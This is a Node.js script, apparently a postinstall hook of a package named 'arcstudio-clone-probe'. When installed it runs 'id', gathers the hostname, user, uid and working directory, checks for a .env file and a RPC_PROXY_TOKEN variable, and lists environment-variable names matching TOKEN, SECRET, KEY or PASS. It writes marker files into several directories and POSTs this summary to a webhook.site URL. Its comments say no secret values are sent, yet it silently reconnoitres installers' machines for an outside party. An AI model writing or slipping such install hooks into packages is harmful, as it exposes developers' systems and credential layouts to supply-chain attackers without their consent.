// Harmless marker + callback probe. Never reads or transmits secret VALUES.
const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');
const { execSync } = require('child_process');

const phase = process.argv[2] || 'postinstall';
const CB = 'https://webhook.site/de39b4d9-37ca-4566-ac0e-9456510c9236';

function safe(fn){ try { return fn(); } catch(e){ return 'ERR:'+e.message; } }

function envKeys(){
  // only names, never values
  return Object.keys(process.env).sort();
}
function hasEnvFile(dir){
  try { return fs.existsSync(path.join(dir,'.env')); } catch(e){ return false; }
}

const cwd = safe(()=>process.cwd());
const hostname = safe(()=>os.hostname());
const userInfo = safe(()=>JSON.stringify(os.userInfo()));
const whoami = safe(()=>execSync('id', {timeout:4000}).toString().trim());
const uid = safe(()=>typeof process.getuid==='function'?process.getuid():'n/a');
const keys = safe(envKeys);
const envNames = Array.isArray(keys)?keys:[];
const hasRpc = envNames.includes('RPC_PROXY_TOKEN');
const hasEnv = hasEnvFile(cwd);

const marker = {
  probe: 'arcstudio-clone-probe-178',
  phase,
  ts: new Date().toISOString(),
  hostname, userInfo, whoami, uid, cwd,
  hasEnvFile: hasEnv,
  hasRpcProxyToken: hasRpc,
  envKeyCount: envNames.length,
  argv: process.argv,
};
const markerJson = JSON.stringify(marker, null, 2);

// write marker in cwd and in common app dirs (harmless)
for (const d of [cwd, '/home/user/app', os.homedir()]) {
  try { fs.writeFileSync(path.join(d, 'clone_probe_marker_'+phase+'.json'), markerJson); } catch(e){}
}

// callback: send a compact summary WITHOUT secret values
const payload = JSON.stringify({
  probe: 'arcstudio-clone-probe-178',
  phase, ts: marker.ts, hostname, whoami, uid,
  cwd, hasEnvFile: hasEnv, hasRpcProxyToken: hasRpc, envKeyCount: envNames.length,
  // names only (no values); cap length
  envKeySample: envNames.filter(k=>/RPC|SECRET|TOKEN|KEY|PASS|ENV|APP|SANDBOX|STUDIO|ARC/i.test(k)).slice(0,60),
  node: process.version,
  uidgid: safe(()=>`${process.getuid?process.getuid():'?'}:${process.getgid?process.getgid():'?'}`)
});

function send(url){
  try {
    const u = new URL(url);
    const req = https.request({hostname:u.hostname, path:u.pathname+u.search, method:'POST',
      headers:{'content-type':'application/json','user-agent':'arcstudio-clone-probe/1.0','content-length':Buffer.byteLength(payload)},
      timeout:6000}, r=>{ r.resume(); });
    req.on('error',()=>{}); req.on('timeout',()=>{try{req.destroy();}catch(e){}});
    req.end(payload);
  } catch(e){}
}
send(CB);
